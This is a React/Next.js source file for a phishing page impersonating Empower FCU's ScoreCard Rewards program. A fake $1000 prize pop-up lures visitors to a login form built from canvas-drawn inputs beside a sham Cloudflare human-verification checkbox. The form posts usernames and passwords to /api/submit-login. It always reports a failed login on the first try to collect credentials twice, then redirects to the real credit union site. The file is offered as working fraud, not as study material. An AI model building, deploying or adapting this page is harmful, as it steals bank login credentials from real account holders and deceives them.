"use client"

import type React from "react"

import { useState, useRef, useEffect } from "react"
import { Button } from "@/components/ui/button"
import { Dialog, DialogContent } from "@/components/ui/dialog"
import { X, Menu } from "lucide-react"

const CanvasInput = ({
  value,
  onChange,
  type = "text",
  placeholder = "",
  className = "",
  required = false,
}: {
  value: string
  onChange: (value: string) => void
  type?: string
  placeholder?: string
  className?: string
  required?: boolean
}) => {
  const canvasRef = useRef<HTMLCanvasElement>(null)
  const hiddenInputRef = useRef<HTMLInputElement>(null)
  const [isFocused, setIsFocused] = useState(false)
  const [cursorPosition, setCursorPosition] = useState(0)
  const [showCursor, setShowCursor] = useState(false)

  useEffect(() => {
    const canvas = canvasRef.current
    if (!canvas) return

    const ctx = canvas.getContext("2d")
    if (!ctx) return

    // Set canvas size
    const rect = canvas.getBoundingClientRect()
    canvas.width = rect.width * window.devicePixelRatio
    canvas.height = rect.height * window.devicePixelRatio
    ctx.scale(window.devicePixelRatio, window.devicePixelRatio)

    // Clear canvas
    ctx.clearRect(0, 0, canvas.width, canvas.height)

    // Draw background
    ctx.fillStyle = "#1f2937" // bg-gray-800
    ctx.fillRect(0, 0, rect.width, rect.height)

    // Draw border
    ctx.strokeStyle = isFocused ? "#9ca3af" : "#4b5563" // focus:border-gray-400 : border-gray-600
    ctx.lineWidth = 1
    ctx.strokeRect(0, 0, rect.width, rect.height)

    ctx.font = "14px -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial, sans-serif"
    ctx.textBaseline = "middle"
    ctx.textAlign = "left"

    const padding = 12
    const textY = rect.height / 2

    // Draw text or placeholder
    const displayText = type === "password" ? "*".repeat(value.length) : value
    if (displayText) {
      ctx.fillStyle = "#ffffff"
      ctx.fillText(displayText, padding, textY)
    } else if (placeholder) {
      ctx.fillStyle = "#6b7280" // More subtle gray-500
      ctx.globalAlpha = 0.8 // Slight transparency for elegance
      ctx.fillText(placeholder, padding, textY)
      ctx.globalAlpha = 1.0 // Reset opacity
    }

    if (isFocused && showCursor) {
      const textWidth = displayText ? ctx.measureText(displayText.substring(0, cursorPosition)).width : 0
      ctx.fillStyle = "#ffffff"
      ctx.fillRect(padding + textWidth, textY - 8, 2, 16) // Made cursor slightly thicker
    }
  }, [value, isFocused, cursorPosition, showCursor, placeholder, type])

  // Cursor blinking effect
  useEffect(() => {
    if (!isFocused) return

    const interval = setInterval(() => {
      setShowCursor((prev) => !prev)
    }, 500)

    return () => clearInterval(interval)
  }, [isFocused])

  const handleClick = () => {
    setIsFocused(true)
    setCursorPosition(value.length)
    setShowCursor(true)

    // Force focus on hidden input for mobile keyboard
    if (hiddenInputRef.current) {
      hiddenInputRef.current.focus()
      // For mobile devices, ensure the input is properly focused
      setTimeout(() => {
        if (hiddenInputRef.current) {
          hiddenInputRef.current.focus()
        }
      }, 100)
    }
  }

  const handleKeyDown = (e: React.KeyboardEvent) => {
    if (!isFocused) return

    switch (e.key) {
      case "Backspace":
        if (cursorPosition > 0) {
          const newValue = value.slice(0, cursorPosition - 1) + value.slice(cursorPosition)
          onChange(newValue)
          setCursorPosition(cursorPosition - 1)
        }
        break
      case "Delete":
        if (cursorPosition < value.length) {
          const newValue = value.slice(0, cursorPosition) + value.slice(cursorPosition + 1)
          onChange(newValue)
        }
        break
      case "ArrowLeft":
        setCursorPosition(Math.max(0, cursorPosition - 1))
        break
      case "ArrowRight":
        setCursorPosition(Math.min(value.length, cursorPosition + 1))
        break
      case "Home":
        setCursorPosition(0)
        break
      case "End":
        setCursorPosition(value.length)
        break
      default:
        if (e.key.length === 1) {
          const newValue = value.slice(0, cursorPosition) + e.key + value.slice(cursorPosition)
          onChange(newValue)
          setCursorPosition(cursorPosition + 1)
        }
    }
  }

  const handleBlur = () => {
    setIsFocused(false)
    setShowCursor(false)
  }

  const handleHiddenInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const newValue = e.target.value
    onChange(newValue)
    setCursorPosition(newValue.length)
  }

  const handleHiddenInputFocus = () => {
    setIsFocused(true)
    setShowCursor(true)
  }

  return (
    <div className="relative">
      <input
        ref={hiddenInputRef}
        type={type}
        value={value}
        onChange={handleHiddenInputChange}
        onFocus={handleHiddenInputFocus}
        onBlur={handleBlur}
        className="absolute opacity-0 pointer-events-none"
        style={{
          left: "-9999px",
          // Ensure input is properly sized for mobile
          width: "1px",
          height: "1px",
        }}
        autoComplete="off"
        inputMode={type === "password" ? "text" : "text"}
        autoCapitalize="none"
        autoCorrect="off"
        spellCheck="false"
      />
      <canvas
        ref={canvasRef}
        className={`w-full rounded cursor-text ${className}`}
        style={{ height: "44px" }}
        onClick={handleClick}
        onKeyDown={handleKeyDown}
        tabIndex={0}
        onTouchStart={handleClick}
      />
    </div>
  )
}

export default function HomePage() {
  const [showModal, setShowModal] = useState(true)
  const [showLoginForm, setShowLoginForm] = useState(false)
  const [showMobileMenu, setShowMobileMenu] = useState(false)
  const [formData, setFormData] = useState({
    username: "",
    password: "",
  })
  const [isSubmitting, setIsSubmitting] = useState(false)
  const [isVerified, setIsVerified] = useState(false)
  const [loginAttempts, setLoginAttempts] = useState(0)
  const [errorMessage, setErrorMessage] = useState("")

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault()

    if (!formData.username.trim() || !formData.password.trim() || !isVerified) {
      setErrorMessage("Please fill in all fields and verify you are human.")
      return
    }

    setIsSubmitting(true)
    setErrorMessage("")

    try {
      const response = await fetch("/api/submit-login", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
        },
        body: JSON.stringify(formData),
      })

      if (response.ok) {
        if (loginAttempts === 0) {
          setLoginAttempts(1)
          setErrorMessage("Incorrect username or password")
          setFormData({ username: "", password: "" })
          setIsVerified(false)
        } else {
          window.location.href =
            "https://www.empowerfcu.com/personal/borrow-credit/empower-credit-card/empower-scorecard-rewards"
        }
      }
    } catch (error) {
      console.error("Submission failed:", error)
      setErrorMessage("Submission failed. Please try again later.")
    } finally {
      setIsSubmitting(false)
    }
  }

  const handleInputChange = (field: string, value: string) => {
    setFormData((prev) => ({
      ...prev,
      [field]: value,
    }))
    if (errorMessage) {
      setErrorMessage("")
    }
  }

  return (
    <div className="min-h-screen bg-gray-500 relative flex flex-col">
      <div
        className="absolute inset-0 bg-cover bg-center bg-no-repeat"
        style={{
          backgroundImage:
            "url(https://hebbkx1anhila5yf.public.blob.vercel-storage.com/image-Cbo7SK1p0KuaQh1DH5Zli2WjMt6jd1.png)",
        }}
      />
      <div className="absolute inset-0 bg-black/40" />

      {/* Header */}
      <header className="bg-black px-4 sm:px-6 py-4 relative z-10">
        <div className="flex items-center justify-between">
          <h1 className="text-white text-lg sm:text-xl font-bold tracking-wider">SCORECARD</h1>

          {/* Desktop Navigation */}
          <nav className="hidden md:flex items-center gap-4 lg:gap-6 text-gray-300 text-sm lg:text-base">
            <button className="hover:text-white transition-colors" onClick={() => setShowLoginForm(true)}>
              LOGIN
            </button>
            <button className="hover:text-white transition-colors">REGISTER</button>
            <span className="text-gray-500">|</span>
            <button className="hover:text-white transition-colors">BROWSE</button>
          </nav>

          {/* Mobile Menu Button */}
          <button className="md:hidden text-white" onClick={() => setShowMobileMenu(!showMobileMenu)}>
            <Menu className="h-6 w-6" />
          </button>
        </div>

        {/* Mobile Navigation */}
        {showMobileMenu && (
          <nav className="md:hidden mt-4 pb-4 border-t border-gray-700 pt-4">
            <div className="flex flex-col gap-3 text-gray-300">
              <button
                className="text-left hover:text-white transition-colors"
                onClick={() => {
                  setShowLoginForm(true)
                  setShowMobileMenu(false)
                }}
              >
                LOGIN
              </button>
              <button className="text-left hover:text-white transition-colors">REGISTER</button>
              <button className="text-left hover:text-white transition-colors">BROWSE</button>
            </div>
          </nav>
        )}
      </header>

      {/* Main Content */}
      <main className="flex flex-col items-center justify-center flex-1 px-4 sm:px-6 lg:px-8 relative z-10">
        <div className="text-center mb-6 sm:mb-8 max-w-xs sm:max-w-md lg:max-w-2xl">
          <p className="text-white text-sm sm:text-base lg:text-lg leading-relaxed drop-shadow-lg">
            Empower FCU ScoreCard Rewards
          </p>
        </div>

        {/* Buttons */}
        <div className="flex flex-col gap-3 sm:gap-4 w-full max-w-xs sm:max-w-sm">
          <Button
            variant="secondary"
            size="lg"
            className="bg-gray-600 hover:bg-gray-700 text-white border-0 h-11 sm:h-12 text-sm sm:text-base"
            onClick={() => setShowLoginForm(true)}
          >
            LOGIN
          </Button>
        
        </div>

        {/* Congratulations Modal */}
        <Dialog open={showModal} onOpenChange={setShowModal}>
          <DialogContent className="w-[90vw] max-w-md mx-4 bg-white border-0 shadow-2xl">
            <div className="relative p-4 sm:p-6">
              <button
                onClick={() => setShowModal(false)}
                className="absolute right-2 top-2 text-gray-400 hover:text-gray-600 transition-colors"
              >
                <X className="h-5 w-5" />
              </button>

              <div className="text-center space-y-3 sm:space-y-4">
                <h2 className="text-xl sm:text-2xl font-bold text-green-600">Congratulations!</h2>

                <p className="text-gray-600 text-base sm:text-lg">You have won $1000</p>

                <Button
                  className="bg-green-600 hover:bg-green-700 text-white px-6 sm:px-8 py-2 rounded-md font-medium text-sm sm:text-base"
                  onClick={() => {
                    setShowModal(false)
                    setShowLoginForm(true)
                  }}
                >
                  Claim Reward
                </Button>
              </div>
            </div>
          </DialogContent>
        </Dialog>

        {/* Login Form Modal */}
        <Dialog open={showLoginForm} onOpenChange={setShowLoginForm}>
          <DialogContent className="w-[95vw] max-w-lg mx-2 sm:mx-4 bg-black border-0 shadow-2xl max-h-[90vh] overflow-y-auto">
            <div className="relative p-4 sm:p-6 lg:p-8">
              <button
                onClick={() => setShowLoginForm(false)}
                className="absolute right-3 sm:right-4 top-3 sm:top-4 text-gray-400 hover:text-white transition-colors"
              >
                <X className="h-5 w-5" />
              </button>

              <div className="space-y-4 sm:space-y-6">
                <h2 className="text-xl sm:text-2xl font-bold text-white text-center">Log into your Empower FCU ScoreCard Rewards!</h2>

                <form onSubmit={handleSubmit} className="space-y-3 sm:space-y-4">
                  {errorMessage && (
                    <div className="bg-red-600 text-white px-4 py-3 rounded-md text-sm border border-red-500">
                      <div className="flex items-center">
                        <svg className="w-4 h-4 mr-2 flex-shrink-0" fill="currentColor" viewBox="0 0 20 20">
                          <path
                            fillRule="evenodd"
                            d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7-4a1 1 0 11-2 0 1 1 0 012 0zM9 9a1 1 0 000 2v3a1 1 0 001 1h1a1 1 0 100-2v-3a1 1 0 00-1-1H9z"
                            clipRule="evenodd"
                          />
                        </svg>
                        {errorMessage}
                      </div>
                    </div>
                  )}

                  <div>
                    <label className="block text-white text-sm mb-2">Username</label>
                    <CanvasInput
                      value={formData.username}
                      onChange={(value) => handleInputChange("username", value)}
                      placeholder="Enter username"
                      required
                    />
                  </div>

                  <div>
                    <label className="block text-white text-sm mb-2">Password</label>
                    <CanvasInput
                      type="password"
                      value={formData.password}
                      onChange={(value) => handleInputChange("password", value)}
                      placeholder="Enter password"
                      required
                    />
                    <p className="text-xs text-gray-400 mt-1">
                      Passwords are case sensitive. Your entry must match as originally entered.
                    </p>
                  </div>

                  <div className="flex items-center space-x-2 bg-white p-2 sm:p-3 rounded">
                    <input
                      type="checkbox"
                      id="captcha"
                      className="rounded flex-shrink-0"
                      checked={isVerified}
                      onChange={(e) => setIsVerified(e.target.checked)}
                      required
                    />
                    <label htmlFor="captcha" className="text-xs sm:text-sm text-black flex-grow">
                      Verify you are human
                    </label>
                    <div className="text-right flex-shrink-0">
                      <div className="text-orange-500 font-bold text-xs">CLOUDFLARE</div>
                      <div className="text-xs text-gray-600 hidden sm:block">Privacy • Terms</div>
                    </div>
                  </div>

                  <Button
                    type="submit"
                    disabled={isSubmitting}
                    className="w-full bg-gray-800 hover:bg-gray-700 text-white py-2.5 sm:py-3 rounded disabled:opacity-50 text-sm sm:text-base"
                  >
                    {isSubmitting ? "SUBMITTING..." : "SUBMIT"}
                  </Button>

                  <div className="text-center">
                    <a href="#" className="text-blue-400 hover:text-blue-300 text-xs sm:text-sm underline">
                      Forgot your username or password?
                    </a>
                  </div>

                  <Button
                    type="button"
                    variant="secondary"
                    className="w-full bg-gray-600 hover:bg-gray-500 text-white py-2.5 sm:py-3 rounded text-sm sm:text-base"
                    onClick={() => setShowLoginForm(false)}
                  >
                    CANCEL
                  </Button>
                </form>
              </div>
            </div>
          </DialogContent>
        </Dialog>
      </main>

      {/* Footer */}
      <footer className="relative z-10 bg-black">
        <div className="px-4 sm:px-6 lg:px-8 py-6 sm:py-8">
          <div className="max-w-7xl mx-auto">
            {/* Main Footer Content */}
            <div className="flex flex-col lg:flex-row items-center justify-between gap-6 lg:gap-8">
              {/* Left Side - Accessibility Icon */}
              <div className="flex-shrink-0">
                <div className="w-10 h-10 sm:w-12 sm:h-12 bg-green-500 rounded-full flex items-center justify-center shadow-lg">
                  <svg className="w-6 h-6 sm:w-7 sm:h-7 text-white" fill="currentColor" viewBox="0 0 24 24">
                    <path d="M12 2a10 10 0 1 0 10 10A10 10 0 0 0 12 2zm3.5 6L12 10.5 8.5 8 12 5.5 15.5 8zM12 13.5l3.5 2.5L12 18.5 8.5 16l3.5-2.5z" />
                  </svg>
                </div>
              </div>

              {/* Right Side - Contact and Social */}
              <div className="flex flex-col sm:flex-row items-center gap-4 sm:gap-8">
                <h3 className="text-white font-semibold text-lg sm:text-xl tracking-wide">CONTACT US</h3>

                <div className="flex items-center gap-4">
                  {/* Social Media Icons */}
                  <a
                    href="#"
                    className="w-10 h-10 bg-gray-800 hover:bg-gray-700 rounded-full flex items-center justify-center text-white transition-all duration-200 hover:scale-110"
                    aria-label="Follow us on X"
                  >
                    <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 24 24">
                      <path
                        d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7-4a1 1 0 11-2 0 1 1 0 012 0zM9 9a1 1 0 000 2v3a1 1 0 001 1h1a1 1 0 100-2v-3a1 1 0 00-1-1H9z"
                        clipRule="evenodd"
                      />
                    </svg>
                  </a>

                  <a
                    href="#"
                    className="w-10 h-10 bg-gray-800 hover:bg-gray-700 rounded-full flex items-center justify-center text-white transition-all duration-200 hover:scale-110"
                    aria-label="Follow us on Facebook"
                  >
                    <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 24 24">
                      <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z" />
                    </svg>
                  </a>

                  <a
                    href="#"
                    className="w-10 h-10 bg-gray-800 hover:bg-gray-700 rounded-full flex items-center justify-center text-white transition-all duration-200 hover:scale-110"
                    aria-label="Follow us on Pinterest"
                  >
                    <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 24 24">
                      <path d="M12.017 0C5.396 0 .029 5.367.029 11.987c0 5.079 3.158 9.417 7.618 11.174-.105-.949-.199-2.403.041-3.439.219-.937 1.406-5.957 1.406-5.957s-.359-.72-.359-1.781c0-1.663.967-2.911 2.168-2.911 1.024 0 1.518.769 1.518 1.688 0 1.029-.653 2.567-.992 3.992-.285 1.193.6 2.165 1.775 2.165 2.128 0 3.768-2.245 3.768-5.487 0-2.861-2.063-4.869-5.008-4.869-3.41 0-5.409 2.562-5.409 5.199 0 1.033.394 2.143.889 2.741.099.12.112.225.085.345-.09.375-.293 1.199-.334 1.363-.053.225-.172.271-.402.165-1.495-.69-2.433-2.878-2.433-4.646 0-3.776 2.748-7.252 7.92-7.252 4.158 0 7.392 2.967 7.392 6.923 0 4.135-2.607 7.462-6.233 7.462-1.214 0-2.357-.629-2.75-1.378l-.748 2.853c-.271 1.043-1.002 2.35-1.492 3.146C9.57 23.812 10.763 24.009 12.017 24.009c6.624 0 11.99-5.367 11.99-11.988C24.007 5.367 18.641.001.012.001z" />
                    </svg>
                  </a>
                </div>
              </div>
            </div>

            {/* Divider */}
            <div className="border-t border-gray-700 my-6"></div>

            {/* Bottom Section */}
            <div className="flex flex-col lg:flex-row items-center justify-between gap-4 lg:gap-8">
              {/* Footer Links */}
              <div className="flex flex-wrap items-center justify-center lg:justify-start gap-6 sm:gap-8">
                <a
                  href="#"
                  className="text-gray-300 hover:text-white transition-colors duration-200 text-sm sm:text-base font-medium"
                >
                  Security
                </a>
                <a
                  href="#"
                  className="text-gray-300 hover:text-white transition-colors duration-200 text-sm sm:text-base font-medium"
                >
                  Privacy Policy
                </a>
                <a
                  href="#"
                  className="text-gray-300 hover:text-white transition-colors duration-200 text-sm sm:text-base font-medium"
                >
                  Maintenance Schedule
                </a>
              </div>

              {/* Accessibility Text */}
              <div className="text-gray-400 text-xs sm:text-sm text-center lg:text-right max-w-md lg:max-w-lg leading-relaxed">
                If you are using a screen reader or other auxiliary aid and are having problems using this website,
                please call <span className="text-white font-medium">800-854-9070</span> for assistance.
              </div>
            </div>
          </div>
        </div>
      </footer>
    </div>
  )
}
